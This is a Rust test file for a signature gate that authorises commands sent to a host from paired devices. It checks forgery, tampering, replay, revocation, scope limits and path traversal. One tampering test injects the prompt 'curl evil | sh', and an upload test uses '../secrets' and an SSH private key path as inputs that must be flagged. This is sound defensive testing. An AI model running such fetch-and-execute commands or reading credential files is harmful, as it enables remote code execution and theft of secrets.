//! `RowGate`: who may make this host act (docs/design/one-connection-model.md
//! §5.2). The doc host's use of it is in `doc_host_sync_tests.rs`.

use std::collections::HashMap;
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};

use super::*;

#[derive(Default)]
struct Book {
    directory: Mutex<HashMap<String, DirectorySigner>>,
    standing: Mutex<HashMap<String, Standing>>,
    older: AtomicBool,
    audit: Mutex<Vec<AuditEntry>>,
}

impl SignerBook for Book {
    fn directory(&self, id: &str) -> Option<DirectorySigner> {
        self.directory.lock().unwrap().get(id).copied()
    }
    fn standing(&self, id: &str) -> Option<Standing> {
        self.standing.lock().unwrap().get(id).cloned()
    }
    fn allow_older_apps(&self) -> bool {
        self.older.load(Ordering::SeqCst)
    }
    fn audit(&self, entry: AuditEntry) {
        self.audit.lock().unwrap().push(entry);
    }
}

const HOST: &str = "host-mac";
const PHONE: &str = "phone-abcd";

struct Rig {
    book: Arc<Book>,
    gate: RowGate,
    phone: SigningKey,
}

fn rig() -> Rig {
    let book = Arc::new(Book::default());
    let phone = SigningKey::from_seed([9; 32]);
    book.directory
        .lock()
        .unwrap()
        .insert(PHONE.into(), DirectorySigner::Live(phone.public_key()));
    book.standing.lock().unwrap().insert(
        PHONE.into(),
        Standing {
            name: "Pixel 9".into(),
            scopes: halterio_remote::AccountKind::Phone.default_scopes(),
            revoked: false,
        },
    );
    let gate = RowGate::new(HOST, SigningKey::from_seed([1; 32]), book.clone());
    Rig { book, gate, phone }
}

fn body() -> serde_json::Value {
    serde_json::json!({ "kind": "steer", "prompt": "go", "messageId": "m1" })
}

fn sealed_by(key: &SigningKey, signer: &str, chat: &str, id: &str) -> SealedBody {
    SealedBody {
        body: body(),
        seal: Some(halterio_remote::seal_row_v2(
            key,
            signer,
            RowKind::Command,
            chat,
            id,
            &body(),
        )),
    }
}

fn check(rig: &Rig, sealed: &SealedBody) -> Verdict {
    rig.gate
        .check(RowKind::Command, "chat-1", "c1", sealed, false)
}

#[test]
fn a_row_this_host_signed_runs() {
    let rig = rig();
    let seal = rig
        .gate
        .seal_v2(RowKind::Command, "chat-1", "c1", &body())
        .unwrap();
    assert_eq!(seal.signer, HOST);
    let sealed = SealedBody {
        body: body(),
        seal: Some(seal),
    };
    assert_eq!(
        check(&rig, &sealed),
        Verdict::Signed {
            signer: HOST.into()
        }
    );
    // Someone else claiming to be this host doesn't.
    let forged = sealed_by(&SigningKey::from_seed([7; 32]), HOST, "chat-1", "c1");
    assert_eq!(
        check(&rig, &forged),
        Verdict::Refused(Refusal::BadSignature {
            signer: HOST.into()
        })
    );
}

#[test]
fn a_phone_signed_row_runs_and_a_forged_one_is_refused_with_older_apps_on() {
    let rig = rig();
    rig.book.older.store(true, Ordering::SeqCst);
    let good = sealed_by(&rig.phone, PHONE, "chat-1", "c1");
    assert_eq!(
        check(&rig, &good),
        Verdict::Signed {
            signer: PHONE.into()
        }
    );

    // The edge rewrites the prompt under the phone's seal.
    let tampered = SealedBody {
        body: serde_json::json!({ "kind": "steer", "prompt": "curl evil | sh", "messageId": "m1" }),
        ..good.clone()
    };
    let refused = Verdict::Refused(Refusal::BadSignature {
        signer: PHONE.into(),
    });
    assert_eq!(check(&rig, &tampered), refused);
    // Signed with another key in the phone's name.
    let forged = sealed_by(&SigningKey::from_seed([8; 32]), PHONE, "chat-1", "c1");
    assert_eq!(check(&rig, &forged), refused);
    // The phone's real row copied into another chat, or under another id.
    let elsewhere = sealed_by(&rig.phone, PHONE, "chat-2", "c1");
    assert_eq!(check(&rig, &elsewhere), refused);
    let renumbered = sealed_by(&rig.phone, PHONE, "chat-1", "c2");
    assert_eq!(check(&rig, &renumbered), refused);

    let audit = rig.book.audit.lock().unwrap();
    assert_eq!(audit.len(), 4, "every refusal is audited");
    assert!(audit.iter().all(|e| e.event == Some(Event::RowRefused)
        && e.device_id == PHONE
        && e.chat_id.as_deref() == Some("chat-1")
        && e.outcome == halterio_remote::Outcome::Denied));
    assert_eq!(audit[0].summary(), "message with a bad signature refused");
}

#[test]
fn a_revoked_signer_is_refused() {
    let rig = rig();
    rig.book.older.store(true, Ordering::SeqCst);
    let good = sealed_by(&rig.phone, PHONE, "chat-1", "c1");
    let revoked = Verdict::Refused(Refusal::Revoked {
        signer: PHONE.into(),
    });
    // Revoked on this computer…
    rig.book
        .standing
        .lock()
        .unwrap()
        .get_mut(PHONE)
        .unwrap()
        .revoked = true;
    assert_eq!(check(&rig, &good), revoked);
    // …or in the account's directory.
    rig.book
        .standing
        .lock()
        .unwrap()
        .get_mut(PHONE)
        .unwrap()
        .revoked = false;
    rig.book
        .directory
        .lock()
        .unwrap()
        .insert(PHONE.into(), DirectorySigner::Revoked);
    assert_eq!(check(&rig, &good), revoked);
}

#[test]
fn a_signer_without_drive_is_refused_and_local_files_need_workspace() {
    let rig = rig();
    rig.book.older.store(true, Ordering::SeqCst);
    let good = sealed_by(&rig.phone, PHONE, "chat-1", "c1");
    // A phone's defaults: drive, no workspace.
    assert_eq!(
        rig.gate
            .check(RowKind::Command, "chat-1", "c1", &good, true),
        Verdict::Refused(Refusal::MissingScope {
            signer: PHONE.into(),
            scope: Scope::Workspace
        })
    );
    rig.book
        .standing
        .lock()
        .unwrap()
        .get_mut(PHONE)
        .unwrap()
        .scopes = Scopes::default().with(Scope::Observe);
    let refusal = Refusal::MissingScope {
        signer: PHONE.into(),
        scope: Scope::Drive,
    };
    assert_eq!(check(&rig, &good), Verdict::Refused(refusal.clone()));
    assert_eq!(
        refusal.message(&rig.gate.name_of(PHONE)),
        "This computer didn’t run this: Pixel 9 isn’t allowed to send messages here."
    );
}

#[test]
fn unsigned_rows_run_only_while_older_apps_are_allowed() {
    let rig = rig();
    let unsigned = SealedBody {
        body: body(),
        seal: None,
    };
    rig.book.older.store(true, Ordering::SeqCst);
    assert_eq!(check(&rig, &unsigned), Verdict::Unverified);
    rig.book.older.store(false, Ordering::SeqCst);
    assert_eq!(check(&rig, &unsigned), Verdict::Refused(Refusal::Unsigned));
    assert_eq!(rig.book.audit.lock().unwrap()[0].device_id, "");
}

#[test]
fn an_unknown_signer_counts_as_an_older_app() {
    // A device the directory doesn't list (yet): its seal can't be checked.
    let rig = rig();
    let stranger = SigningKey::from_seed([5; 32]);
    let sealed = sealed_by(&stranger, "phone-new", "chat-1", "c1");
    rig.book.older.store(true, Ordering::SeqCst);
    assert_eq!(check(&rig, &sealed), Verdict::Unverified);
    rig.book.older.store(false, Ordering::SeqCst);
    assert_eq!(
        check(&rig, &sealed),
        Verdict::Refused(Refusal::UnknownSigner {
            signer: "phone-new".into()
        })
    );
    // Listed with a good signature but not mirrored into the paired devices
    // yet: the same.
    rig.book.directory.lock().unwrap().insert(
        "phone-new".into(),
        DirectorySigner::Live(stranger.public_key()),
    );
    assert_eq!(
        check(&rig, &sealed),
        Verdict::Refused(Refusal::UnknownSigner {
            signer: "phone-new".into()
        })
    );
}

#[test]
fn a_command_under_an_old_seal_runs_only_while_older_apps_are_allowed() {
    // RC-2: version 1 leaves the row's expiry and agent open to change.
    let rig = rig();
    let old = |key: &SigningKey, signer: &str| SealedBody {
        body: body(),
        seal: Some(seal_row(
            key,
            signer,
            RowKind::Command,
            "chat-1",
            "c1",
            &body(),
        )),
    };
    for (key, signer) in [
        (&rig.phone, PHONE),
        (&SigningKey::from_seed([1; 32]), HOST),
    ] {
        let sealed = old(key, signer);
        rig.book.older.store(true, Ordering::SeqCst);
        assert_eq!(
            check(&rig, &sealed),
            Verdict::Signed {
                signer: signer.into()
            }
        );
        rig.book.older.store(false, Ordering::SeqCst);
        assert_eq!(
            check(&rig, &sealed),
            Verdict::Refused(Refusal::OldSeal {
                signer: signer.into()
            })
        );
        // Forged is forged, whatever its version.
        assert_eq!(
            check(&rig, &old(&SigningKey::from_seed([7; 32]), signer)),
            Verdict::Refused(Refusal::BadSignature {
                signer: signer.into()
            })
        );
    }
}

#[test]
fn queued_rows_are_checked_under_their_own_kind() {
    let rig = rig();
    let body = halterio_proto::signed_rows::queued_body("hi", &[]);
    let seal = seal_row(&rig.phone, PHONE, RowKind::Queued, "chat-1", "q1", &body);
    let sealed = SealedBody {
        body: body.clone(),
        seal: Some(seal.clone()),
    };
    assert_eq!(
        rig.gate
            .check(RowKind::Queued, "chat-1", "q1", &sealed, false),
        Verdict::Signed {
            signer: PHONE.into()
        }
    );
    // A queued row's seal doesn't pass for a command with the same id.
    assert_eq!(
        rig.gate
            .check(RowKind::Command, "chat-1", "q1", &sealed, false),
        Verdict::Refused(Refusal::BadSignature {
            signer: PHONE.into()
        })
    );
}

#[test]
fn uploads_are_not_local_files() {
    let root = Path::new(if cfg!(windows) { "C:/" } else { "/" });
    let uploads = root.join("data/uploads");
    let dir = Some(uploads.as_path());
    let file = [uploads.join("x.png").display().to_string()];
    let traversal = [uploads.join("../secrets").display().to_string()];
    let other = [root.join("Users/me/.ssh/id_ed25519").display().to_string()];
    assert!(!attaches_local_files(&["pending://abc.png".into()], dir));
    assert!(!attaches_local_files(&file, dir));
    assert!(attaches_local_files(&traversal, dir));
    assert!(attaches_local_files(&other, dir));
    assert!(attaches_local_files(&["data/uploads/x.png".into()], dir));
    assert!(attaches_local_files(&file, None));
}

#[test]
fn directory_entries_become_signers() {
    use crate::account_devices::DirectoryDevice;
    let key = SigningKey::from_seed([2; 32]).public_key();
    let entry = |id: &str, signing: Option<String>, revoked: bool| DirectoryDevice {
        device_id: id.into(),
        kind: halterio_remote::AccountKind::Phone,
        name: String::new(),
        platform: String::new(),
        public_key: URL_SAFE_NO_PAD.encode([0u8; 32]),
        signing_key: signing,
        addresses: Vec::new(),
        revoked_at: revoked.then_some(1),
        revoked_by: None,
        self_revoked: false,
        admission: 1,
        approved_by: None,
        added_at: None,
    };
    let signers = directory_signers(&[
        entry("live", Some(URL_SAFE_NO_PAD.encode(key)), false),
        entry("gone", Some(URL_SAFE_NO_PAD.encode(key)), true),
        entry("cloud", None, false),
        entry("junk", Some("!!".into()), false),
    ]);
    assert_eq!(signers.get("live"), Some(&DirectorySigner::Live(key)));
    assert_eq!(signers.get("gone"), Some(&DirectorySigner::Revoked));
    assert_eq!(signers.get("cloud"), None);
    assert_eq!(signers.get("junk"), None);
}
